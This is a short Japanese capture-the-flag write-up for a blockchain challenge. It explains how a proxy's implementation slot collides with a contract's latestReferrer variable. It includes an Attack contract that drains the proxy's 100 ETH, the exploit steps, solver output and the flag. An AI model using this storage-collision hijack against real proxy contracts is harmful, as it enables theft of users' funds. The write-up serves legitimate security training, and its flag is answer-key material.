# blockchain-referral

配布は `Chal.sol` / `Proxy.sol` / `Setup.sol` の3つ

Setupで Proxy 越しに Chal に 100 ETH 突っ込まれてて、Proxy の残高を 0 にしたら勝ち

```solidity
function isSolved() public view returns (bool) {
    return address(TARGET).balance == 0;
}
```

Proxy は自作のやつで、fallback で `implementation` に delegatecall してるだけ

```solidity
contract Proxy {
    address public implementation;   // slot 0
    address public admin;            // slot 1
    ...
}
```

で、Chal の方の変数の並び

```solidity
contract Chal {
    address public latestReferrer;                  // slot 0
    mapping(address => uint256) public balances;    // slot 1
    mapping(address => uint256) public referrals;   // slot 2
```

delegatecall なのでストレージは Proxy のものが使われる
`latestReferrer` と `implementation` が両方 slot 0 で被ってる　ガバ

`deposit(referrer)` で `latestReferrer = referrer` が誰でも書けるので、referrer に自分のコントラクトを渡せば implementation がそれに差し替わる

```solidity
function deposit(address referrer) external payable {
    require(referrer != msg.sender, "No self referrals");
    ...
        latestReferrer = referrer;   // ← slot 0 = implementation
```

あとは差し替え先に全額送金する関数を置いとくだけ

```solidity
contract Attack {
    function drain(address payable recipient) external {
        uint256 amount = address(this).balance;
        (bool success, ) = recipient.call{value: amount}("");
        require(success, "Drain failed");
    }
}
```

流れ
1. Attack をデプロイ
2. Proxy に `deposit(Attack)` を投げて implementation を上書き
3. Proxy に `drain(自分)` を投げる → delegatecall で Attack のコードが Proxy の文脈で動いて 100 ETH 抜ける

solver は `solver.py`
最初 EIP-1559 のtxに `gasPrice` 混ぜて `Unknown kwargs: ['gasPrice']` で死んだので、legacy tx に寄せて書き直した

```
[3/4] Overwriting implementation
New implementation: 0xd053b4D9AFEBfB028d0AFBaB725Ed170B8D1dA9E
Implementation hijacked successfully
[4/4] Draining proxy
Remaining balance: 0 wei
isSolved(): True
```

nc で 3 選んだらflag

# flag
```
PP{st0r4g3_c0ll1s10n_r3f3rr4l::-MGWVanIDR_p}
```
